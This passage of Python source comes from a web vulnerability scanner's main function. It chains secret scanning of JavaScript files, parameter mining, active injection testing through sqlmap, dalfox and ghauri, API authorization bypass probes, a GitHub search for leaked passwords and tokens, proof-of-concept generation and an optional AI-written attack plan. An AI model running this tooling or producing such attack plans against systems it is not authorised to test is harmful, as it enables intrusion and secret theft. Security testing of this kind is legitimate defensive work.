        for _hurl in cov_hosts[:8]:                 # collect JS across hosts, not just primary
            ju_list, nxt_routes = collect_js_urls(_hurl)
            js_urls.extend(ju_list)
            all_routes.update(nxt_routes)
        js_urls = list(dict.fromkeys(js_urls))
        all_oauth = set()
        for ju in js_urls[:60]:
            sec_list, ep_list = scan_js_secrets(ju)
            all_endpoints.update(ep_list)
            try:
                _, _, js_body = http_get(ju, timeout=8)
                all_oauth.update(extract_oauth_and_redirects(js_body.decode("utf-8","replace")))
            except Exception: pass
            for sf in sec_list:
                all_findings.append({"severity":sf["severity"],"category":"js-secrets","title":f"Secret in JS: {sf.get('type',sf.get('detail',''))}","url":sf["url"],"command":sf.get("command",""),"evidence":f"{sf.get('detail','')} | Sample: {sf.get('sample','')}","remediation":sf.get("remediation","")})
        if all_oauth: result.oauth_params = sorted(list(all_oauth))

    # 19. Wayback + param mining
    if args.wayback or args.param_mine:
        ui.phase("19. Wayback Machine + Param Mining")
        wb_urls = fetch_wayback_params(domain)
        console.print(f"  Found {len(wb_urls)} historical parameterised URL(s)")
        all_endpoints.update(wb_urls[:200])
        # Enrich with the real discovery tools (gau/waybackurls/katana) when present
        tool_urls, ran_disc = enrich_urls_with_tools(domain, base_url)
        if ran_disc:
            console.print(f"  discovery tools ({', '.join(ran_disc)}) → {len(tool_urls)} URL(s)"
                          if HAS_RICH else f"  discovery tools: {len(tool_urls)} URL(s)")
            all_endpoints.update(tool_urls[:2000])
        if args.param_mine:
            live_param_urls = [lh["url"] for lh in live]
            all_params = mine_parameters(wb_urls + live_param_urls)
            result.parameters = all_params
            console.print(f"  Mined {len(all_params)} unique parameter name(s)")

    result.routes    = sorted(list(all_routes))
    result.endpoints = sorted(list(all_endpoints))

    # 19b. DEEP active injection across the WHOLE discovered parameter surface
    if getattr(args, "deep", False):
        ui.phase("19b. Deep Active Injection")
        dtargets = active_param_targets(result, scan_urls, base_url)
        # Active parameter discovery: when passive sources found few/no ?param URLs
        # (SPA / auth-walled targets), arjun brute-forces HIDDEN params on the live
        # endpoints so injection has a real surface to fire at.
        if shutil.which("arjun"):
            arjun_eps = list(dict.fromkeys(
                [base_url] + [lh["url"] for lh in live]
                + [e for e in (result.endpoints or []) if "?" not in e][:20]))
            arjun_urls = run_arjun(arjun_eps)
            if arjun_urls:
                console.print(f"  arjun discovered {len(arjun_urls)} hidden-parameter URL(s)"
                              if HAS_RICH else f"  arjun: {len(arjun_urls)} hidden-param URL(s)")
                dtargets = list(dict.fromkeys(dtargets + arjun_urls))
        console.print(f"  Testing {len(dtargets)} parameterised URL(s) "
                      f"[{'ACTIVE: time/cmdi/OOB on' if args.active else 'safe: error/boolean/diff only'}]")
        for df in run_deep_injection(dtargets, oob=args.oob, active=args.active):
            all_findings.append(df)
        # reflected-XSS + SSTI across every discovered parameterised URL, not just base
        for u in dtargets[:20]:
            for xf in detect_reflected_xss(u): all_findings.append(xf)
            for sf in detect_ssti(u):          all_findings.append(sf)
        # Full-capability external scanners: dalfox (WAF-evasion + DOM mining + blind),
        # sqlmap, ghauri — run the real tools, not a re-implementation.
        ext_findings, ran = run_external_injection(dtargets, oob=args.oob,
                                                    active=args.active, min_conf=args.min_confidence,
                                                    base_url=base_url, out_dir=out_dir)
        if ran:
            console.print(f"  external scanners: {', '.join(ran)} "
                          f"→ {len(ext_findings)} finding(s)"
                          if HAS_RICH else f"  external scanners ({', '.join(ran)}): {len(ext_findings)}")
        for xf in ext_findings:
            all_findings.append(xf)

    # 19c. API endpoint auto-exploit (GET/OPTIONS only; never blind writes)
    if getattr(args, "api_exploit", False):
        ui.phase("19c. API Endpoint Auto-Exploit")
        n0 = len(all_findings)
        auth_a = _header_list_to_dict(getattr(args, "auth_a", None))
        auth_b = _header_list_to_dict(getattr(args, "auth_b", None))
        for f in auto_test_api_endpoints(result, base_url):
            all_findings.append(f)
        # expanded safe auto-tests: broken-auth, 401/403 bypass, BOLA enum, mass-assign leads
        console.print("  deep API probe: broken-auth · 403/401 bypass · BOLA/ID enum · mass-assign leads [GET/HEAD only]")
        for f in api_deep_probe(result, base_url, auth_a=auth_a or None, allow_enum=True):
            all_findings.append(f)
        # n8n-specific REST probe + version→CVE mapping (fires only if the host is n8n)
        for f in n8n_probe(base_url, result):
            all_findings.append(f)
        if auth_a and auth_b:
            console.print("  2-account IDOR/BOLA auto-diff (GET-only) enabled")
            for f in auto_idor_diff(result, base_url, auth_a, auth_b):
                all_findings.append(f)
        elif auth_a or auth_b:
            console.print("  [dim]--auth-a and --auth-b are both required for the IDOR auto-diff; skipping it.[/dim]"
                          if HAS_RICH else "  (need both --auth-a and --auth-b for IDOR diff; skipping)")
        console.print(f"  API auto-exploit produced {len(all_findings)-n0} finding(s) "
                      "[GET/HEAD/OPTIONS only — no blind writes]")

    # 20. S3
    if args.s3:
        ui.phase("20. Cloud Storage Check")
        for sf in check_s3_buckets(domain):
            all_findings.append({"severity":sf["severity"],"category":"s3","title":f"Cloud storage: {sf['detail']}","url":f"https://{sf['bucket']}.s3.amazonaws.com","command":sf.get("command",""),"evidence":sf.get("snippet",""),"remediation":sf.get("remediation","")})

    # 21. GitHub
    if args.github_repo and args.github_token:
        ui.phase("21. GitHub Recon")
        import_findings = []
        headers = {"Authorization":f"token {args.github_token}","Accept":"application/vnd.github.v3+json"}
        for pat in ["password","secret","api_key","apikey","token"][:5]:
            try:
                st, _, b = http_get(f"https://api.github.com/search/code?q={pat}+repo:{args.github_repo}", headers=headers, timeout=10)
                if st == 200:
                    data = json.loads(b); total = data.get("total_count",0)
                    if total > 0:
                        all_findings.append({"severity":"High","category":"github","title":f"GitHub: {total} matches for '{pat}' in {args.github_repo}","url":f"https://github.com/{args.github_repo}","command":f"gh search code '{pat}' --repo {args.github_repo}","evidence":f"{total} matches found","remediation":"Rotate secret; use GitHub secret scanning"})
            except Exception: pass

    # 22. nuclei
    if args.nuclei:
        ui.phase("22. nuclei Scan")
        for url in scan_urls[:3]:
            for n in run_nuclei(url, out_dir, include_cve=args.cve,
                                update_templates=getattr(args, "update_templates", False)):
                if "error" in n: all_passed.append(f"nuclei: {n['error']}")
                else: all_findings.append(n)

    # 23. CVE fingerprints
    if args.cve:
        ui.phase("23. CVE Fingerprints")
        for url in cov_hosts:
            for cf in check_cve_fingerprints(url): all_findings.append(cf)

    # 23b. Live NVD CVE feed — fresh CVEs matched to detected technologies
    if getattr(args, "cve_feed", False):
        ui.phase("23b. Live CVE Feed (NVD)")
        feed = run_cve_feed(result)
        console.print(f"  {len(feed)} fresh CVE lead(s) from NVD for detected tech")
        for cf in feed: all_findings.append(cf)

    # 24. Import Dalfox
    if args.import_dalfox:
        p = Path(args.import_dalfox)
        if p.exists():
            df = parse_dalfox_output(p.read_text(encoding="utf-8",errors="replace"), args.min_confidence)
            all_findings.extend(df)
            console.print(f"  Imported {len(df)} Dalfox finding(s)")

    # 25. Import nuclei JSONL
    if args.import_nuclei:
        p = Path(args.import_nuclei)
        if p.exists():
            nf = parse_nuclei_jsonl(p.read_text(encoding="utf-8",errors="replace"))
            all_findings.extend(nf)
            console.print(f"  Imported {len(nf)} nuclei finding(s)")

    # Finalise
    all_findings = dedup_findings(all_findings)
    result.findings = all_findings
    result.passed   = all_passed
    # Attach exploitation plans + write PoC files (the whole point: make it reportable)
    if not args.no_exploit:
        attach_exploitation(result, domain, out_dir)

    # Verification: actively re-test each finding; optionally drop the unverified.
    if args.verify:
        ui.phase("Verification — re-testing findings")
        run_verification(all_findings, domain)
        if args.confirmed_only:
            # STRICT send-to-team mode: only machine-confirmed real findings.
            kept = [f for f in all_findings if f.get("verify", {}).get("status") == "confirmed"]
            dropped = len(all_findings) - len(kept)
            ui._clear_status()
            RAW.print(f"  [dim]--confirmed-only: kept {len(kept)} confirmed, hid {dropped} "
                      f"(unconfirmed + noise) — zero-FP send-to-team view[/dim]"
                      if HAS_RICH else
                      f"  --confirmed-only: kept {len(kept)} confirmed, hid {dropped}")
            all_findings = kept
            result.findings = all_findings
        elif args.verified_only:
            # keep what's reportable: machine-confirmed + genuine leads to review;
            # drop only the info/hardening/speculative noise.
            kept = [f for f in all_findings if f.get("verify", {}).get("status") in ("confirmed", "review")]
            dropped = len(all_findings) - len(kept)
            ui._clear_status()
            RAW.print(f"  [dim]--verified-only: kept {len(kept)} reportable (confirmed + to-review), "
                      f"hid {dropped} noise (use --verify alone to see everything)[/dim]"
                      if HAS_RICH else
                      f"  --verified-only: kept {len(kept)} reportable, hid {dropped} noise")
            all_findings = kept
            result.findings = all_findings

    result.summary  = {
        "total":    len(all_findings),
        "critical": sum(1 for f in all_findings if f.get("severity")=="Critical"),
        "high":     sum(1 for f in all_findings if f.get("severity")=="High"),
        "medium":   sum(1 for f in all_findings if f.get("severity")=="Medium"),
        "low":      sum(1 for f in all_findings if f.get("severity")=="Low"),
        "passed":   len(all_passed),
    }

    # Print — detailed, severity-sorted report view (findings also streamed live
    # above as they were discovered). Always shown, even in quiet mode.
    ui._clear_status()
    if all_findings:
        if HAS_RICH: RAW.rule(f"[bold red]FINDINGS ({len(all_findings)})")
        else: RAW.print(f"\n{'='*60} FINDINGS ({len(all_findings)})")
        for f in sorted(all_findings, key=lambda x: SEV_ORDER.get(x.get("severity","Info"),4)):
            print_finding(f)
    else:
        if HAS_RICH: RAW.rule("[bold green]NO CONFIRMED FINDINGS")
        else: RAW.print(f"\n{'='*60} NO CONFIRMED FINDINGS")
        if args.verified_only or args.confirmed_only:
            RAW.print("  [dim]Nothing passed active verification on this run — no false positives to waste the team's time.[/dim]"
                      if HAS_RICH else "  Nothing passed active verification (no false positives).")
            RAW.print("  [dim]Re-run with [bold]--verify[/bold] (no --confirmed-only/--verified-only) to see every candidate + why each was dropped.[/dim]"
                      if HAS_RICH else "  Re-run with --verify to see candidates + why dropped.")
        else:
            RAW.print("  [dim]Nothing reportable surfaced. Try --full / --deep, or --verbose to watch every phase.[/dim]"
                      if HAS_RICH else "  Nothing reportable surfaced. Try --full / --deep, or --verbose.")
        # Surface the discovered attack surface so the run isn't a dead end — the
        # API endpoints are where the real (authenticated) IDOR/BOLA/auth bugs live.
        api_eps = [e for e in (result.endpoints or []) if "/api/" in e or e.rstrip("/").endswith("/api")]
        api_eps = list(dict.fromkeys(api_eps))[:20]
        if api_eps:
            _tested = getattr(args, "api_exploit", False)
            RAW.print(("\n  [bold]API attack surface[/bold] "
                       + ("[green](auto-tested this run — nothing confirmed)[/green]:" if _tested
                          else "[yellow](run --api-exploit/--redteam to auto-test)[/yellow]:"))
                      if HAS_RICH else "\n  API attack surface:")
            for e in api_eps:
                RAW.print(f"    [cyan]{e}[/cyan]" if HAS_RICH else f"    {e}")
            RAW.print("  [dim]→ Auto-tested: missing-authz, broken-auth, 401/403 bypass, BOLA/ID-enum. "
                      "Still need YOUR two test accounts: cross-account IDOR + mass-assignment "
                      "(add --auth-a/--auth-b, or see the report's by-hand appendix).[/dim]"
                      if HAS_RICH else
                      "  → Auto-tested authz/bypass/BOLA. Cross-account IDOR + mass-assignment need --auth-a/--auth-b.")

    # ASCII chart
    print_ascii_chart(all_findings)

    # ── AI triage / attack plan (optional) ───────────────────────────────────
    if args.ai_triage or args.ai_plan or args.ai_analyze:
        if args.ai_provider == "auto":
            provider, model = ai_detect_provider()
        else:
            provider = args.ai_provider
            model = args.ai_model or {"ollama":"llama3.2","groq":"llama-3.3-70b-versatile",
                                      "anthropic":os.environ.get("ANTHROPIC_MODEL","claude-sonnet-5-5")}.get(provider,"")
        if args.ai_model:
            model = args.ai_model
        if provider == "none":
            ui.note("\n[yellow]⚠ AI triage requested but no provider found.[/yellow]\n"
                    "  Ollama: brew install ollama && ollama pull llama3.2 && ollama serve\n"
                    "  Groq:   export GROQ_API_KEY=gsk_...\n"
                    "  Claude: export ANTHROPIC_API_KEY=sk-ant-..." if HAS_RICH else
                    "\n⚠ AI triage requested but no provider found (set up Ollama/Groq/Anthropic).")
        else:
            if args.ai_triage:
                ui._clear_status()
                RAW.rule(f"[bold magenta]AI TRIAGE ({provider}/{model})") if HAS_RICH else RAW.print(f"\n=== AI TRIAGE ({provider}/{model})")
                result.ai_triage = run_ai_triage(all_findings, provider, model, args.ai_min_sev)
                ui._clear_status()
                confirmed = [t for t in result.ai_triage if t.get("decision") == "CONFIRMED"]
                RAW.print(f"  ✅ Confirmed: {len(confirmed)} | ❌ Rejected: "
                          f"{sum(1 for t in result.ai_triage if t.get('decision')=='REJECTED')} | "
                          f"⚠ Likely-FP: {sum(1 for t in result.ai_triage if t.get('decision')=='LIKELY_FP')}")
                for t in sorted(confirmed, key=lambda x: -x.get("cvss",0))[:5]:
                    RAW.print(f"    🎯 CVSS {t.get('cvss',0):.1f} — {t.get('report_title') or t.get('title','')[:60]}")
            if args.ai_plan:
                ui._clear_status()
                RAW.rule("[bold magenta]AI ATTACK PLAN") if HAS_RICH else RAW.print("\n=== AI ATTACK PLAN")
                result.ai_plan = ai_attack_plan(domain, all_findings, provider, model)
                RAW.print(result.ai_plan[:600])
            if args.ai_analyze:
                ui._clear_status()
                RAW.rule(f"[bold magenta]AI DEEP ANALYSIS ({provider}/{model})") if HAS_RICH else RAW.print(f"\n=== AI DEEP ANALYSIS ({provider}/{model})")
                RAW.print("  (reviewing the whole scan for gaps the scanner missed…)")
                result.ai_analysis = ai_deep_analysis(result, provider, model)
                RAW.print(result.ai_analysis[:900])

    s = result.summary
    ui._clear_status()
    if HAS_RICH:
        RAW.rule("[bold green]SUMMARY")
        RAW.print(f"  🔴 Critical:{s['critical']}  🟠 High:{s['high']}  🟡 Medium:{s['medium']}  🔵 Low:{s['low']}  ✅ Passed:{s['passed']}")
    else:
        RAW.print(f"\nSUMMARY: Critical={s['critical']} High={s['high']} Medium={s['medium']} Low={s['low']} Passed={s['passed']}")

    generate_markdown(result, md_path)
    # ONE report: the automated modules now exercise the old MANUAL playbook
    # (IDOR/BOLA, broken-auth, 403/401 bypass, SSRF, SSTI, SQLi, the OOB cmdi
    # battery…). We no longer emit a separate _MANUAL.md; only the handful of
    # checks that genuinely need YOUR test accounts are appended here.
    if args.manual:
        try:
            with open(md_path, "a", encoding="utf-8") as fh:
                fh.write("\n\n" + _residual_manual_md(result, domain, base_url))
        except Exception:
            pass
    RAW.print(f"\n📄 Markdown: {md_path}")
    if args.json:
        generate_json(result, jp)
        RAW.print(f"📄 JSON    : {jp}")
    if args.html:
        hp = out_dir / f"{stem}.html"
        generate_html(result, hp)
        RAW.print(f"📄 HTML    : {hp}")
    if args.sarif:
        sp = out_dir / f"{stem}.sarif"
        generate_sarif(result, sp)
        RAW.print(f"📄 SARIF   : {sp}")

    close_client()
    OOB.stop()

if __name__ == "__main__":
    try:
        main()
    finally:
        close_client()
        OOB.stop()
